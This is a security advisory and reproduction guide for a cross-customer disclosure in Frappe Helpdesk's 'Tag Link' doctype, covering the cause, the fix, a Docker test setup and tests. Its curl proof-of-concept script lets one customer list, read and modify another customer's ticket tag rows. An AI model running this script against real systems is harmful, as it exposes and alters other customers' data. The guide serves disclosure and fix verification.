# Testing Tag Link cross-customer permissions

A step-by-step guide to reproduce, fix and verify the `Tag Link` cross-customer
disclosure on Frappe Helpdesk, from a clean environment. It gives the exact
commands, the URLs to use, and the expected output **with and without** the fix,
so the result can be checked by anyone, not just reproduced once.

- **What it is:** a logged-in customer can read, and modify, the IDs and
  subjects of every other customer's tickets.
- **Where:** the framework's `Tag Link` doctype, which Helpdesk writes to by
  tagging each requester's first ticket.
- **Severity:** CVSS v4.0 `AV:N/AC:L/AT:N/PR:L/UI:N/VC:L/VI:L/VA:N/SC:N/SI:N/SA:N`
  (Medium). Requires a low-privilege account; exposes ticket numbers and
  subjects, not bodies or attachments.
- **Fix:** two hooks in `helpdesk/extends/tag_link.py` + `helpdesk/hooks.py`.

> This document and its scripts are for verifying the fix on a disposable, local
> test instance using dummy data. Do not run the reproduction against a shared or
> production system or against data that is not yours.

## Contents

1. [The vulnerability](#1-the-vulnerability)
2. [The fix](#2-the-fix)
3. [A clean test environment from scratch](#3-a-clean-test-environment-from-scratch)
4. [Reproduce it — without the fix](#4-reproduce-it--without-the-fix)
5. [Apply the fix](#5-apply-the-fix)
6. [Verify it — with the fix](#6-verify-it--with-the-fix)
7. [Expected results, side by side](#7-expected-results-side-by-side)
8. [Automated tests](#8-automated-tests)
9. [One-shot manual script](#9-one-shot-manual-script)
10. [Troubleshooting](#10-troubleshooting)

---

## 1. The vulnerability

### What `Tag Link` is

When any document is tagged, Frappe stores the tag as a `Tag Link` row holding
the tagged document's `document_type`, `document_name`, and a human-readable
`title`. For an HD Ticket, that `title` is the **ticket subject**.

Helpdesk tags each requester's **first ticket** with a tag called "First Ticket"
(`HD Ticket.tag_first_ticket` → `add_tag`). So every customer's first ticket
produces a `Tag Link` row whose `title` is that ticket's subject and whose
`document_name` is that ticket's ID.

### Why it leaks

In stock Frappe, `Tag Link` grants `read`, `write` and `create` to the built-in
`All` role, which every logged-in user has. Frappe does ship a
`permission_query_conditions` for `Tag Link`
([frappe#41365](https://github.com/frappe/frappe/pull/41365)), but it only
filters by **doctype** — it limits a user to tags on doctypes they can read, not
to tags on the specific documents they can read:

```python
# frappe/desk/doctype/tag_link/tag_link.py  (stock)
def get_permission_query_conditions(user=None):
    ...
    readable_doctypes = ", ".join(repr(dt) for dt in get_doctypes_with_read(user))
    return f""" `tabTag Link`.`document_type` in ({readable_doctypes}) """
```

A Helpdesk customer may read the `HD Ticket` doctype (their own tickets), so this
condition lets them list the `Tag Link` rows of **all** HD Tickets. And because
the query condition only covers list endpoints, reading one row by name and
writing a row are not restricted at all.

### What is and is not exposed

| Exposed | Protected |
|---|---|
| Ticket **ID** (`document_name`) of every ticket | Ticket **body** / description |
| Ticket **subject** (`title`) of every ticket | Comments, communications, attachments |
| Ability to **modify / delete** another ticket's Tag Link row | The ticket document itself (`/api/resource/HD Ticket/<id>` → 403) |

The ticket document stays protected by Helpdesk's own `HD Ticket` permission
query; only the tag metadata leaks.

---

## 2. The fix

Two hooks, both registered in `helpdesk/hooks.py`, backed by
`helpdesk/extends/tag_link.py`:

| Hook | Function | Covers |
|---|---|---|
| `permission_query_conditions["Tag Link"]` | `tag_link_query` | lists, reports, `get_list`, `get_value` |
| `has_permission["Tag Link"]` | `has_permission` | reading one row by name, and writes |

Both are required: query conditions do not apply to a single-document read or to
a write. Each limits a non-privileged user to the `Tag Link` rows they own
(`owner == user`), read from the database rather than trusted from the request.
Agents, Agent Managers, System Managers and Administrator keep full visibility,
which the agent desk relies on. Tagging a ticket is unaffected, because Frappe
inserts the row with `ignore_permissions`.

The complete source is in [Appendix A](#appendix-a-the-fix-source).

---

## 3. A clean test environment from scratch

A single disposable container with an un-customized Helpdesk, pinned to the same
commits as the reference deployment: frappe `v16.65.0`, helpdesk `0503116`,
telephony `99c0c3b`.

### Prerequisites

- Docker (Docker Desktop, OrbStack, or any Docker Engine).
- The two files below, in an empty directory. The exact files live in
  [`docs/testing/tag-link/`](./tag-link/) next to this guide
  (`docker-compose.yml`, `init.sh`, `reproduce.sh`); they are reproduced here so
  the guide stands alone.

**`docker-compose.yml`**

```yaml
name: frappe-val
services:
  mariadb:
    image: mariadb:10.8
    command: [--character-set-server=utf8mb4, --collation-server=utf8mb4_unicode_ci, --skip-character-set-client-handshake, --skip-innodb-read-only-compressed]
    environment: {MYSQL_ROOT_PASSWORD: "123"}
    healthcheck: {test: ["CMD", "mysqladmin", "ping", "-h", "localhost", "-p123"], interval: 5s, timeout: 5s, retries: 30}
  redis:
    image: redis:alpine
  frappe:
    image: frappe/bench:latest
    command: bash /workspace/init.sh
    depends_on: {mariadb: {condition: service_healthy}, redis: {condition: service_started}}
    working_dir: /home/frappe
    volumes: [".:/workspace"]
    ports: ["127.0.0.1:8201:8000"]
```

**`init.sh`**

```bash
#!/bin/bash
set -ex
printf '[client]\nssl=0\nssl-verify-server-cert=0\n' > /home/frappe/.my.cnf
if [ -f /home/frappe/frappe-bench/.init_done ]; then cd /home/frappe/frappe-bench; exec bench start; fi
[ -d /home/frappe/frappe-bench/apps/frappe ] || bench init --skip-redis-config-generation --frappe-branch v16.65.0 frappe-bench
cd /home/frappe/frappe-bench
bench set-mariadb-host mariadb
bench set-redis-cache-host redis://redis:6379
bench set-redis-queue-host redis://redis:6379
bench set-redis-socketio-host redis://redis:6379
sed -i '/redis/d;/watch/d' ./Procfile
pin() { [ -d apps/$1 ] || bench get-app "https://github.com/frappe/$1" --skip-assets
        git -C apps/$1 fetch --unshallow upstream || true
        git -C apps/$1 fetch upstream "+refs/heads/*:refs/remotes/upstream/*"
        git -C apps/$1 checkout -f "$2"; }
pin telephony 99c0c3b
pin helpdesk 0503116
bench setup requirements
bench build
bench new-site val.localhost --force --mariadb-root-password 123 --admin-password admin --no-mariadb-socket
bench --site val.localhost install-app telephony
bench --site val.localhost install-app helpdesk
bench use val.localhost
touch .init_done
echo INIT_DONE
exec bench start
```

### Bring it up

```bash
docker compose up -d
# First run builds the bench; wait for it to finish (a few minutes):
docker logs -f frappe-val-frappe-1   # Ctrl-C once you see: INIT_DONE
```

### Access

| | |
|---|---|
| **URL** | <http://127.0.0.1:8201> |
| **Login** | `Administrator` / `admin` |
| **Site** | `val.localhost` (the only site, so the published port serves it directly — no `Host` header needed) |

A fresh install is **vulnerable**: it has none of the customizations that could
mask or re-introduce the issue (no Server Scripts, no custom DocPerms, no theme).

---

## 4. Reproduce it — without the fix

Confirm first that the fix is **not** present:

```bash
docker exec frappe-val-frappe-1 \
  grep -c '"Tag Link"' /home/frappe/frappe-bench/apps/helpdesk/helpdesk/hooks.py
# expected: 0
```

Now run the reproduction. Paste this whole block into a terminal; it creates two
customers, has each open a ticket (which tags it), then acts **as customer A**
against customer B's data. It uses only `curl`.

```bash
# ---- reproduce.sh : run against a LOCAL disposable site only ----
BASE=${BASE:-http://127.0.0.1:8201}
ADMIN_PASSWORD=${ADMIN_PASSWORD:-admin}
RUN=$(date +%s); PASS="Local#Test-$RUN-x"; DIR=$(mktemp -d)

call() { curl -s -b "$DIR/$1" -c "$DIR/$1" -X "$2" "$BASE$3" \
  -H 'Content-Type: application/json' ${4:+-d "$4"}; }
login() { call "$1" POST /api/method/login "{\"usr\":\"$2\",\"pwd\":\"$3\"}" >/dev/null; }
code() { curl -s -o /dev/null -w '%{http_code}' -b "$DIR/a" "$@"; }

# Two customers; each opens a first ticket through the portal endpoint (this tags it)
login admin Administrator "$ADMIN_PASSWORD"
for c in a b; do
  call admin POST "/api/resource/User" \
    "{\"email\":\"$c-$RUN@example.com\",\"first_name\":\"$c\",\"user_type\":\"Website User\",\"send_welcome_email\":0,\"new_password\":\"$PASS\",\"roles\":[{\"role\":\"HD Customer\"}]}" >/dev/null
  login "$c" "$c-$RUN@example.com" "$PASS"
  call "$c" POST "/api/method/helpdesk.helpdesk.doctype.hd_ticket.api.new" \
    "{\"doc\":{\"subject\":\"Secret-$c-$RUN\",\"description\":\"body of $c\"}}" >/dev/null
done

# B's Tag Link row and B's ticket ID, both resolved as Administrator
LINK_B=$(call admin GET "/api/resource/Tag%20Link?filters=%5B%5B%22title%22,%22=%22,%22Secret-b-$RUN%22%5D%5D" \
  | sed -n 's/.*"name": *"\([^"]*\)".*/\1/p')
echo "B's Tag Link row: ${LINK_B:?not found}"
TICKET_B=$(call admin GET "/api/resource/Tag%20Link/$LINK_B" \
  | sed -n 's/.*"document_name": *"\([^"]*\)".*/\1/p')

echo "== As customer A =="
LIST=$(call a GET "/api/resource/Tag%20Link?fields=%5B%22document_name%22,%22title%22%5D&limit_page_length=0")
grep -q "Secret-a-$RUN" <<<"$LIST" && echo "list own subject:   visible"  || echo "list own subject:   hidden"
grep -q "Secret-b-$RUN" <<<"$LIST" && echo "list B's subject:   LEAKED"   || echo "list B's subject:   hidden"
echo "read B's row by name:  $(code "$BASE/api/resource/Tag%20Link/$LINK_B")"
echo "modify B's row:        $(code -X PUT -H 'Content-Type: application/json' -d '{"title":"CHANGED-BY-A"}' "$BASE/api/resource/Tag%20Link/$LINK_B")"
echo "open B's ticket body:  $(code "$BASE/api/resource/HD%20Ticket/$TICKET_B")"
rm -r "$DIR"
```

**Expected output without the fix:**

```text
B's Tag Link row: <random-id>
== As customer A ==
list own subject:   visible
list B's subject:   LEAKED
read B's row by name:  200
modify B's row:        200
open B's ticket body:  403
```

Customer A sees customer B's ticket subject, reads the tag row directly, and
**changes** it — while B's ticket body stays protected (`403`).

---

## 5. Apply the fix

The fix is **one new module** plus **two lines** in `hooks.py`. Applying it as this
delta works on any Helpdesk version, including an older pinned one — it does not
drag in unrelated changes from a newer branch base.

**Step 1 — add the module and the test** (full source of the module in
[Appendix A](#appendix-a-the-fix-source)). Fetching the two files from the branch:

```bash
APP=/home/frappe/frappe-bench/apps/helpdesk
docker exec -w $APP frappe-val-frappe-1 \
  git fetch https://github.com/b-hdev/helpdesk security/tag-link-cross-tenant-leak
docker exec -w $APP frappe-val-frappe-1 \
  git checkout FETCH_HEAD -- helpdesk/extends/tag_link.py helpdesk/tests/test_tag_link_permission.py
```

**Step 2 — register the two hooks** in `helpdesk/hooks.py`: one line in
`permission_query_conditions`, one in `has_permission`:

```python
permission_query_conditions = {
    ...
    "Tag Link": "helpdesk.extends.tag_link.tag_link_query",
}

has_permission = {
    ...
    "Tag Link": "helpdesk.extends.tag_link.has_permission",
}
```

> On a tree already at the branch's base you may instead
> `git checkout FETCH_HEAD -- helpdesk/hooks.py`. On an **older** install (such as
> a pinned `0503116`), add only the two lines: the branch's full `hooks.py` carries
> later, unrelated hooks that the older app does not implement.

**Step 3 — clear the cache and restart (mandatory).** Hooks are cached in Redis
and read once at boot; without both steps the change silently has no effect. Run
`bench` from the bench directory (`-w`), or it will not find the site:

```bash
docker exec -w /home/frappe/frappe-bench frappe-val-frappe-1 bench --site val.localhost clear-cache
docker compose restart frappe
# wait: docker logs -f frappe-val-frappe-1   (Ctrl-C at the ready line)
```

**Step 4 — confirm:**

```bash
docker exec frappe-val-frappe-1 \
  grep -c '"Tag Link"' /home/frappe/frappe-bench/apps/helpdesk/helpdesk/hooks.py
# expected: 2
```

You can also confirm Frappe merged the query hook (it becomes a two-element list,
the stock one plus `tag_link_query`):

```bash
docker exec -w /home/frappe/frappe-bench frappe-val-frappe-1 \
  bench --site val.localhost execute frappe.get_hooks --kwargs "{'hook':'permission_query_conditions'}" \
  | tr ',' '\n' | grep -i "tag link"
# expected: ...get_permission_query_conditions AND ...helpdesk.extends.tag_link.tag_link_query
```

---

## 6. Verify it — with the fix

Run the **exact same** `reproduce.sh` block from section 4 again (it makes new
users and tickets each time, so no cleanup is needed).

**Expected output with the fix:**

```text
B's Tag Link row: <random-id>
== As customer A ==
list own subject:   visible
list B's subject:   hidden
read B's row by name:  403
modify B's row:        403
open B's ticket body:  403
```

Customer A still sees their own tag, but B's subject is gone from the list, and
reading or modifying B's row is refused. Ticket creation (`.../hd_ticket/api.new`
in the script) still succeeds, which proves the fix does not block the normal
flow.

### Agents and admins are unaffected (control)

An agent must still see every tag, or the desk breaks. The automated test
`test_agent_reads_all_tag_links` (section 8) covers this: it creates an agent and
asserts the agent still lists both customers' rows, with the fix applied. Admin
and agent visibility is also shown in the matrix (`L6`, `L7`) run by the test kit.

---

## 7. Expected results, side by side

| Action (as customer A) | Without the fix | With the fix |
|---|---|---|
| List `Tag Link`, own subject | visible | visible |
| List `Tag Link`, **another customer's** subject | **LEAKED** | hidden |
| Read another customer's row by name | `200` | `403` |
| Modify another customer's row | `200` (changed) | `403` |
| Open another customer's ticket body | `403` | `403` |
| **Agent** lists `Tag Link` | all rows | all rows |
| **Admin** lists `Tag Link` | all rows | all rows |
| Customer opens a ticket in the portal | works, tagged | works, tagged |

---

## 8. Automated tests

The fix ships `helpdesk/tests/test_tag_link_permission.py`. Run it on a
development site (it creates users and tickets). Start the bench's redis first.

```bash
W="docker exec -w /home/frappe/frappe-bench frappe-val-frappe-1"
$W bench --site val.localhost set-config allow_tests true
$W bench --site val.localhost clear-cache
$W bench --site val.localhost run-tests --app helpdesk \
  --module helpdesk.tests.test_tag_link_permission
```

| Test | Checks |
|---|---|
| `test_customer_lists_only_own_tag_links` | A's list has A's row, not B's |
| `test_customer_cannot_read_other_tag_link_by_name` | A reads own row; is refused B's |
| `test_customer_cannot_change_other_tag_link` | A's edit of B's row is refused; stored title unchanged |
| `test_agent_reads_all_tag_links` | an agent still sees both rows |

**Expected:** `Ran 4 tests` … `OK`.

To prove the tests detect the bug, remove the two `Tag Link` lines from
`helpdesk/hooks.py`, clear the cache and run again: the three customer tests must
**fail** and the agent test must pass.

---

## 9. One-shot manual script

`reproduce.sh` from section 4 is the whole manual test. It is designed to run
unchanged before and after the fix; only the three result lines change. Keep
`BASE` pointed at a local disposable site. If you serve the site on another port
or host, set `BASE` and `ADMIN_PASSWORD` in the environment before running it.

---

## 10. Troubleshooting

- **The fix seems to have no effect.** Hooks are cached in Redis and loaded at
  boot. You must *both* clear the cache *and* restart the web process — one
  without the other leaves the stale hooks live:
  `bench --site <site> clear-cache` then `docker compose restart frappe`. Confirm
  with the `get_hooks` command in section 5.
- **`bench` says `Error: No such option: --site`.** `bench` locates the site from
  the current directory. Run it from the bench root, e.g.
  `docker exec -w /home/frappe/frappe-bench <container> bench --site <site> …`.
- **`B's Tag Link row: not found`.** The first-ticket tag runs on ticket
  creation; make sure the two `api.new` calls returned a ticket (no rate-limit
  `429`). On a fresh container this is not an issue; after many runs the portal
  endpoint may rate-limit — wait a minute or recreate the container.
- **A test shows every row for a customer.** `frappe.get_all` ignores
  permissions by design; the tests use `frappe.get_list`. Do not switch them.
- **Results differ from this table on your instance.** A Server Script of type
  "Permission Query" or custom DocPerms on `Tag Link` change the outcome. Compare
  against a clean container first — that is the point of this setup.

---

## Appendix A: the fix source

`helpdesk/extends/tag_link.py` (new file) and the two lines added to
`helpdesk/hooks.py`. The authoritative copy is the one in the branch; this is
reproduced for review convenience.

```python
# helpdesk/hooks.py
permission_query_conditions = {
    ...
    # Frappe only filters Tag Link by doctype, which leaks ticket subjects
    # across the customer boundary. See helpdesk/extends/tag_link.py.
    "Tag Link": "helpdesk.extends.tag_link.tag_link_query",
}

has_permission = {
    ...
    "Tag Link": "helpdesk.extends.tag_link.has_permission",
}
```

See `helpdesk/extends/tag_link.py` in this branch for `tag_link_query`,
`has_permission`, and `_is_privileged`, with the full rationale in the module
docstring.
